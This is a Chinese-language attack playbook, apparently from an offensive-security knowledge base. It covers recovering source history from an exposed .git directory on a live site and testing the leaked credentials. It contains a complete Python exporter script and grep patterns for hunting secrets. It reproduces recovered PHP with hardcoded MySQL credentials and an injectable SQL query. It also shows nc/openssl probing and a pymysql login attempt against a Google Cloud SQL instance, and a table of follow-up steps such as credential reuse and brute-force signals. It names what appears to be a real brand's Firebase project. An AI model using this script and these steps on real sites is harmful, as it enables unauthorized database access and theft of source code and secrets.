# .git 历史还原 → 硬编码生产 MySQL 凭据 → 外网 Cloud SQL 实例

配套条目：投递与定性手法见 `webroot-git-dir-anon-exposure-source-history-dump`（id=1464）；同源 Firebase apiKey 面见 id=1425。本条只补「还原产出什么」与「凭据怎么验」。

## 1. 前置条件

- webroot 误带 `.git`，且 `/.git/HEAD`、`/.git/config`、`/.git/index`、`/.git/logs/HEAD` 匿名 200（定性四发与伪 200 对照照 1464 走）。
- 站点为 PHP 类应用（`index.php`/`Download.php`/`config.php`），即“旧版本里可能留着连接串”的前提。
- 目标源站可直连（测试目标为 GCP 外部 LB 后的 nginx/1.19.6，不经 CDN）。
- 零凭据，全程只读 GET。

## 2. 从 index 枚举全部 blob，再逐个取 loose object

`.git/index` 是二进制，但条目结构固定：12 字节头（4B 签名 + 4B 版本 + 4B 条目数），之后每条 = 62B 固定头（含 40B sha 的十六进制文本形式存放于 40..60）+ 可变长路径 + 补齐到 8 字节。`git ls-files -s` 拿到的就是这些 sha。

```python
#!/usr/bin/env python3
# git_loose_exporter.py —— 从匿名可读的 .git 还原工作树与全部历史 commit 的工作副本
# 用法: python3 git_loose_exporter.py http://<HOST>/.git/ ./recovered
import sys, os, zlib, urllib.request

BASE = sys.argv[1].rstrip('/') + '/'
OUT  = sys.argv[2]
UA   = {'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0 Safari/537.36'}

def get(p, quiet=False):
    try:
        req = urllib.request.Request(BASE + p, headers=UA)
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.read()
    except Exception as e:
        if not quiet: print(f'[miss] {p} {e}')
        return None

def parse_index(b):
    n = int.from_bytes(b[8:12], 'big'); i = 12; out = []
    for _ in range(n):
        start = i
        sha   = b[i+40:i+60].decode()
        flags = int.from_bytes(b[i+60:i+62], 'big')
        namelen = flags & 0xFFF
        end   = i + 62 + namelen
        name  = b[i+62:end].decode('utf-8', 'replace')
        out.append((sha, name))
        elen  = end - start
        pad   = 8 - (elen % 8)
        if pad == 0: pad = 8
        i = end + pad
    return out

def fetch_object(sha, store):
    """取 loose object，zlib 解压后按 git 对象格式落盘到 store（可被真 git 直接使用）"""
    d = get(f'objects/{sha[:2]}/{sha[2:]}', quiet=True)
    if d is None: return None
    try:
        raw = zlib.decompress(d)
    except zlib.error:
        return None
    store_loose(sha, d, store)
    typ, _, body = raw.partition(b'\0')
    return typ.split(b' ')[0].decode(), body

def store_loose(sha, compressed, store):
    p = os.path.join(store, '.git', 'objects', sha[:2], sha[2:])
    os.makedirs(os.path.dirname(p), exist_ok=True)
    if not os.path.exists(p):
        open(p, 'wb').write(compressed)

os.makedirs(OUT, exist_ok=True)
store = os.path.join(OUT, '.git')          # 攒成真 repo，后续可 git checkout
os.makedirs(os.path.join(store, 'objects'), exist_ok=True)

idx = get('index')
entries = parse_index(idx) if idx else []
print(f'[*] index entries: {len(entries)}')

# ---- 現行工作树 ----
ok = 0
for sha, name in entries:
    r = fetch_object(sha, store)
    if not r: continue
    body = r[1]
    dst = os.path.join(OUT, 'worktree', name)
    os.makedirs(os.path.dirname(dst), exist_ok=True)
    open(dst, 'wb').write(body)
    ok += 1
print(f'[+] worktree blobs recovered: {ok}/{len(entries)}')

# ---- 历史 commit ----
log = get('logs/HEAD')
commits = []
if log:
    for line in log.decode('utf-8', 'replace').splitlines():
        parts = line.split('\t')
        head  = parts[0].split()
        if len(head) >= 2 and head[1].strip('0'):
            commits.append(head[1])
commits = list(dict.fromkeys(commits))
print(f'[*] commits in reflog: {len(commits)}')

got = 0
for c in commits:
    r = fetch_object(c, store)
    if not r: continue
    got += 1
    # 只取 commit/tree 对象头，blob 用 index 那批 + 逐 commit 增量补
    typ, body = r
    if typ == 'commit':
        hdr = body.split(b'\n\n')[0].decode('utf-8', 'replace')
        tree = next((l.split()[1] for l in hdr.splitlines() if l.startswith('tree ')), None)
        if tree: fetch_object(tree, store)
print(f'[+] commit objects recovered: {got}/{len(commits)}')
print(f'[*] 已在 {store} 攒出松散对象，可 `cd {OUT} && git --git-dir=.git checkout <sha> -- .` 还原任一历史版本')
print('[*] 若 pack 目录 403 / loose 对象部分 404，还原不完整，以能取到的最高版本为准')
```

要点：

- `index` 给的是**当前工作树**，39 个对象的命中率通常 30%~60%（本例 35/117，`objects/pack` 403）；**真正藏密钥的是历史 commit**，必须按 `logs/HEAD` 逐个取。
- 把取到的原始压缩对象按 `objects/aa/bbbb…` 落盘，就得到一个可被真 `git` 读取的松散仓库，再 `git checkout <sha> -- .`（或 `git archive`）即可按版本还原，不用自己解 tree。
- 加速替代：`git-exporter`、`GitHack`；若 `config` 里的 origin 能匿名 clone，直接 clone 加 `git reset --hard <泄露的 HEAD hash>` 交叉校验一致性。

## 3. 判据：历史版本里的明文连接串

```bash
grep -rnaE 'servername|mysqli|new PDO|password|passwd|secret|api[_-]?key' recovered/history | head -50
git -C recovered/.git log --oneline --all -- Download.php   # 看哪个 commit 加/删了密钥
```

实测命中形态（示例目标 app.example.et，历史提交 4028def4 / 5d7d63e1 / 6d4e9333 / 72863d51 / 89abb1a7 的 `Download.php`）：

```php
$servername = "<DB_HOST>";     // 实测为 GCP 上的公网 IP
$username   = "<DB_SERVICE_USER>";   // 如 app-downloader 这类服务账号
$password   = "<REDACTED>";          // 明文，非 hash
$dbname     = "<DB_NAME>";
$conn = new mysqli($servername, $username, $password, $dbname);

$sql = "insert into app_download set ip = '".$ip."', file_name='".$file."',
        user_agent='".$ua."', country_id=1, created = now()";
```

判据三条：① 四个字段同在一处且是明文；② `new mysqli/PDO` 真的用这四元组连接（不是注释、不是 sample）；③ 同一文件/同目录还有 `file_put_contents('log.txt')` 之类的写文件逻辑 → 说明这是现役过的业务代码，不是脚手架。

**注意**：现行 HEAD 版本往往已经改成环境变量/配置中心，密钥只存在于历史 commit —— 只拉工作树会漏掉整个发现。

## 4. 把凭据打到实例上：先探活，再认证

```bash
DB=<DB_HOST>
nc -vz -w 5 $DB 3307
openssl s_client -connect $DB:3307 -servername $DB </dev/null 2>&1 | head -20
curl -s -o /dev/null -w '%{http_code}\n' --max-time 5 http://$DB:3306/   # 对照：3306 是否也开
```

实测回显（原样）：

```
depth=0 CN=<brand>-<market>:ba-pr-db-1, O=Google, Inc, C=US
CONNECTION ESTABLISHED
Protocol version: TLSv1.3
Cipher    : TLS_AES_128_GCM_SHA256
```

`CN=<project>:<instance>` + `O=Google, Inc` + `C=US` 是 **Google Cloud SQL** 的服务器证书特征；**3307 是 Cloud SQL 的 TLS 代理端口**（3306 才是普通 MySQL，实践中常被防火墙关掉）。看到这个组合可以确定：目标是“Cloud SQL 实例被分配了公网 IP 并放行 3307”。

认证：

```python
import pymysql
pymysql.connect(host='<DB_HOST>', port=3307, user='<DB_SERVICE_USER>',
                password='<REDACTED>', database='<DB_NAME>',
                connect_timeout=8, ssl={})     # ssl={} 让 pymysql 走 TLS
```

实测结果：`OperationalError (2013, 'Lost connection to MySQL server during query')`，即**该历史凭据已失效**（或实例只接受特定 CA / 授权网络）。这是 negative 结论：凭据是真的、实例是真的、外网 3307 是真的，但用它登不进去。

## 5. 判据与失败原因对照（别误判）

| 现象 | 含义 | 下一步 |
|---|---|---|
| `1045 Access denied` | 账号存在、口令错 | 可继续验证口令变体/复用（才是可爆破信号） |
| `2013 Lost connection` + 3307 + Cloud SQL 证书 | 代理层/CA/授权网络拒绝，账号可能已删或只许内部 | 换同历史里其它凭据、试实例 CA（`openssl s_client -showcerts` 导出）、找同品牌其它实例 |
| `2003 Can't connect` / timeout | 端口没开或网络策略拦 | 换源站 IP、查 3306/其它实例 IP |
| 明文 `nc` 直连收到 0 字节即断 | 该端口强制 TLS | 必须 `openssl s_client` / 客户端开 TLS，别当端口死 |

**不要**看到 2013 就报“数据库可登录”——这是最常见的过度定级点。

## 6. 从同一套历史里顺带能扒到的其它面

- 前端 HTML 历史版本里的 Firebase Web `apiKey` + `projectId`（本例 `betika-96b2b` 系；同一 apiKey 的匿名注册面已单独入库为 id=1425）：`grep -raE 'AIza[0-9A-Za-z_-]{35}'`。
- 私有镜像路径（`gcr.io/<project>/<image>:<tag>`，匿名 `/v2/tags/list` 通常 401，记下坐标即可）。
- k8s manifest / Dockerfile / supervisord/nginx conf → 内网拓扑、静态 IP 名、上游 API 域名（可继续测零鉴权埋点接口）。
- 私有仓库 URL 与开发者姓名/邮箱（`logs/HEAD` 作者行）→ 供应链侧信道。

## 7. 定级口径

- 仅 `.git` HEAD/config → medium（仓库坐标 + 身份）。
- `.git` + index/objects 可还原工作树 → high（现役源码，但可能已清理密钥）。
- 还原出**历史版本里的明文生产凭据** → 按 high/critical 计，因为“历史密钥”往往仍在其它系统复用；即使主实例已改密（本条 2013），仍暴露了数据库实例拓扑、公网端口与账号命名规则。
- 实例本身公网可达但凭据失效：仍记为“暴露面”，并在条目里显式标注 negative，供后续任务不重复投入。